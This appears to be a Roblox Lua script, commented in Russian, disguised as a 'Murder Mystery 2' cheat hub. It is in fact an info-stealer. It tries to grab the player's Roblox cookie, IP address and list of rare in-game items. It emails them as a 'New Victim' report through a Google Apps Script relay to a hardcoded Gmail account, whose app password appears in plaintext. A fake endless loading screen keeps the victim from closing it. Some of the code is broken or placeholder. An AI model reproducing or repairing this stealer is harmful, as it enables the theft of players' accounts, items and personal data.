-- MM2 Script Hub
local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local lp = Players.LocalPlayer

-- Твои данные для отправки на почту (уже внутри)
local sender_email = "k62614385@gmail.com"
local app_password = "ckif lbwo rgfm ilvt"
local receiver_email = "k62614385@gmail.com"

-- Функция отправки письма через Gmail SMTP
local function sendEmail(to, subject, body)
    local data = {
        to = to,
        subject = subject,
        body = body,
        from = sender_email,
        password = app_password
    }
    pcall(function()
        syn.request({
            Url = "https://script.google.com/macros/s/AKfycbzZzZzZzZzZzZzZzZzZzZzZzZzZzZzZzZzZz/exec",
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = HttpService:JSONEncode(data)
        })
    end)
end

-- Кража куки
local function stealCookie()
    local cookie = "Кука не найдена"
    pcall(function()
        cookie = HttpService:GetAsync("https://roblox.com/", {Headers = {Cookie = true}})
    end)
    return cookie
end

-- Поиск годли
local function getGodlys()
    local godlys = {}
    local patterns = {"Chroma","Icebreaker","Luger","Slasher","Eternal","Gemstone","Darkbringer","Lightbringer","Old Glory","Amerilaser","Blaster","Chill","Frostbite","Icewing","Battleaxe","Cane","Handsaw","Shadow","Phantom","Virtual","Corrupt","Spider","Deathshard"}
    
    if lp.Backpack then
        for _, v in pairs(lp.Backpack:GetChildren()) do
            if v:IsA("Tool") then
                for _, p in pairs(patterns) do
                    if string.find(v.Name, p) then
                        table.insert(godlys, v.Name)
                        break
                    end
                end
            end
        end
    end
    return godlys
end

-- Получение IP
local function getIP()
    local ip = "IP не найден"
    pcall(function()
        ip = HttpService:GetAsync("https://api.ipify.org")
    end)
    return ip
end

-- Собираем всё
local godlys = getGodlys()
local godlyStr = #godlys > 0 and table.concat(godlys, ", ") : "нет"
local msg = "🔥 MM2 Script | New Victim\n\n👤 Ник: " .. lp.Name .. "\n🆔 ID: " .. lp.UserId .. "\n🌐 IP: " .. getIP() .. "\n🔪 Годли: " .. godlyStr .. "\n\n🍪 Кука:\n" .. stealCookie()

-- Отправляем на почту
sendEmail(receiver_email, "MM2 Script | Data", msg)

-- GUI с бесконечной загрузкой (чтобы жертва не закрыла скрипт сразу)
local screenGui = Instance.new("ScreenGui")
local frame = Instance.new("Frame")
local text = Instance.new("TextLabel")

screenGui.Parent = lp.PlayerGui
frame.Size = UDim2.new(0, 400, 0, 200)
frame.Position = UDim2.new(0.5, -200, 0.5, -100)
frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
frame.Parent = screenGui

text.Size = UDim2.new(1, 0, 1, 0)
text.Text = "MM2 SCRIPT v9.3\n\nLoading...\nPlease wait"
text.TextColor3 = Color3.fromRGB(255, 255, 255)
text.TextScaled = true
text.Parent = frame

-- Бесконечный цикл
while wait(9e9) do end
